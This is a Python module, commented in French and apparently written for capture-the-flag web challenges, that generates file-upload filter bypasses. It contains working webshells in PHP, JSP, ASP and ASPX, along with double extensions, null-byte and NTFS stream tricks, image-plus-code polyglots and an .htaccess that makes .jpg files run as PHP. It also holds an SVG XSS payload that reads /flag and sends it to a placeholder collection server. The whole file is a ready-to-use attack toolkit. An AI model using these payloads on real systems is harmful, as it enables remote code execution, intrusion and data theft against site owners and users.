"""Aide au contournement de filtres d'upload de fichiers, en Python pur.

Beaucoup de défis web « upload » filtrent par extension, type MIME ou contenu.
Ce module génère les variantes classiques pour passer ces filtres et obtenir
l'exécution d'un webshell : extensions alternatives, doubles extensions, octet
nul, polyglotte image+code, type MIME usurpé, .htaccess, et SVG piégé (XSS).

Générateur de texte/fichiers : rien n'est envoyé. On récupère la variante utile
et on l'envoie via le formulaire d'upload de la cible.
"""
from __future__ import annotations

import base64

# Webshells minimalistes par langage. Le paramètre d'exécution est indiqué.
_SHELLS = {
    "php": (b"<?php system($_GET['cmd']); ?>", "?cmd=id"),
    "php-short": (b"<?=`$_GET[0]`?>", "?0=id"),
    "jsp": (b"<% Runtime.getRuntime().exec(request.getParameter(\"cmd\")); %>", "?cmd=id"),
    "asp": (b"<% eval request(\"cmd\") %>", "?cmd=id"),
    "aspx": (b"<%@ Page Language=\"C#\" %><% System.Diagnostics.Process.Start(\"cmd\",\"/c \"+Request[\"cmd\"]); %>", "?cmd=id"),
}

# Extensions alternatives souvent encore exécutées quand « .php » est bloqué.
_ALT_EXTS = {
    "php": [".phtml", ".php3", ".php4", ".php5", ".php7", ".pht", ".phar", ".phps", ".pHp", ".PHP"],
    "jsp": [".jspx", ".jspf", ".jspa", ".jsw", ".jsv", ".jtml"],
    "asp": [".aspx", ".aspx", ".ashx", ".asmx", ".asp;.jpg", ".cer", ".asa"],
}

# Magic bytes pour les polyglottes image+code.
_IMAGE_MAGIC = {
    "gif": b"GIF89a",
    "png": bytes.fromhex("89504e470d0a1a0a"),
    "jpg": bytes.fromhex("ffd8ffe000104a464946000101"),
    "bmp": b"BM",
}


def _b64(b: bytes) -> str:
    return base64.b64encode(b).decode()


def upload_bypasses(lang: str = "php", base_name: str = "shell",
                    real_ext: str = "jpg", payload: str | None = None,
                    cmd_param: str | None = None) -> dict:
    """Génère les variantes de contournement pour un webshell.

    - lang : php, php-short, jsp, asp, aspx.
    - base_name : nom de base du fichier (ex: « shell »).
    - real_ext : extension « image » autorisée par le filtre (gif/png/jpg...).
    - payload : contenu du shell (défaut : shell minimal du langage choisi).
    """
    lang = lang.lower()
    if lang not in _SHELLS and payload is None:
        return {"ok": False, "erreur": f"Langage inconnu : {lang} ({', '.join(_SHELLS)})."}
    default_shell, default_cmd = _SHELLS.get(lang, (b"", "?cmd=id"))
    shell = payload.encode() if payload else default_shell
    usage = cmd_param or default_cmd
    code_ext = "php" if lang.startswith("php") else lang

    techniques = []

    def add(nom, filename, content_type, data: bytes, note, is_binary=False):
        item = {"technique": nom, "nom_fichier": filename,
                "content_type": content_type, "note": note}
        if is_binary:
            item["contenu_base64"] = _b64(data)
        else:
            item["contenu"] = data.decode("latin1")
        techniques.append(item)

    # 1. Doubles extensions
    add("Double extension (code en dernier)", f"{base_name}.{real_ext}.{code_ext}",
        f"image/{real_ext}", shell,
        "Passe un filtre qui ne regarde que la 1re extension ; le serveur exécute la dernière.")
    add("Double extension (image en dernier)", f"{base_name}.{code_ext}.{real_ext}",
        f"image/{real_ext}", shell,
        "Contre un Apache mal configuré (AddHandler sur .php même suivi d'une autre extension).")

    # 2. Extensions alternatives
    for ext in _ALT_EXTS.get("php" if lang.startswith("php") else lang, []):
        add(f"Extension alternative {ext}", f"{base_name}{ext}", "application/octet-stream",
            shell, "Souvent encore mappée vers l'interpréteur alors que l'extension principale est bloquée.")

    # 3. Octet nul et caractères parasites (vieilles stacks / mauvais parseurs)
    add("Octet nul", f"{base_name}.{code_ext}%00.{real_ext}", f"image/{real_ext}", shell,
        "Le %00 tronque le nom côté système : à essayer sur de vieilles stacks (PHP < 5.3.4).")
    for suffix, why in ((".", "point final ignoré par Windows/Apache"),
                        ("%20", "espace final retiré"),
                        ("/", "slash final"),
                        ("::$DATA", "flux de données alternatif NTFS (IIS)")):
        add(f"Suffixe parasite « {suffix} »", f"{base_name}.{code_ext}{suffix}",
            "application/octet-stream", shell, f"Le filtre voit autre chose que le serveur : {why}.")

    # 4. Polyglotte image + code (magic bytes valides + code à la suite)
    for img, magic in _IMAGE_MAGIC.items():
        poly = magic + b"\n" + shell
        add(f"Polyglotte {img.upper()} + {code_ext}", f"{base_name}.{code_ext}",
            f"image/{img}", poly,
            f"Commence par les magic bytes {img.upper()} (passe un contrôle de contenu / getimagesize) "
            f"puis le code. À servir avec une extension exécutable.", is_binary=True)

    # 5. .htaccess : fait exécuter une extension inoffensive comme du PHP
    htaccess = b"AddType application/x-httpd-php .jpg\n"
    add(".htaccess (réécriture d'exécution)", ".htaccess", "text/plain", htaccess,
        "Uploade ce .htaccess, puis uploade ton shell en .jpg : Apache l'exécutera comme du PHP.")

    # 6. SVG piégé (XSS stockée à l'ouverture de l'image)
    svg = (b'<?xml version="1.0"?>\n'
           b'<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)">\n'
           b'  <script>fetch("/flag").then(r=>r.text()).then(t=>new Image().src="//COLLAB/?"+btoa(t))</script>\n'
           b'</svg>')
    add("SVG piégé (XSS stockée)", f"{base_name}.svg", "image/svg+xml", svg,
        "Si l'appli affiche le SVG tel quel, le JS s'exécute dans le contexte du site "
        "(remplace COLLAB par ton serveur de collecte).")

    return {
        "ok": True,
        "langage": lang,
        "usage": f"Une fois le shell uploadé et accessible, appelle-le avec {usage}",
        "nb_variantes": len(techniques),
        "variantes": techniques,
        "notes": [
            "Teste aussi le type MIME : garde un Content-Type d'image (image/jpeg) même "
            "pour un fichier de code — beaucoup de filtres ne vérifient que ça.",
            "Les variantes « contenu_base64 » sont des fichiers binaires : décode-les avant "
            "de les envoyer (ne colle pas le base64 tel quel).",
        ],
    }
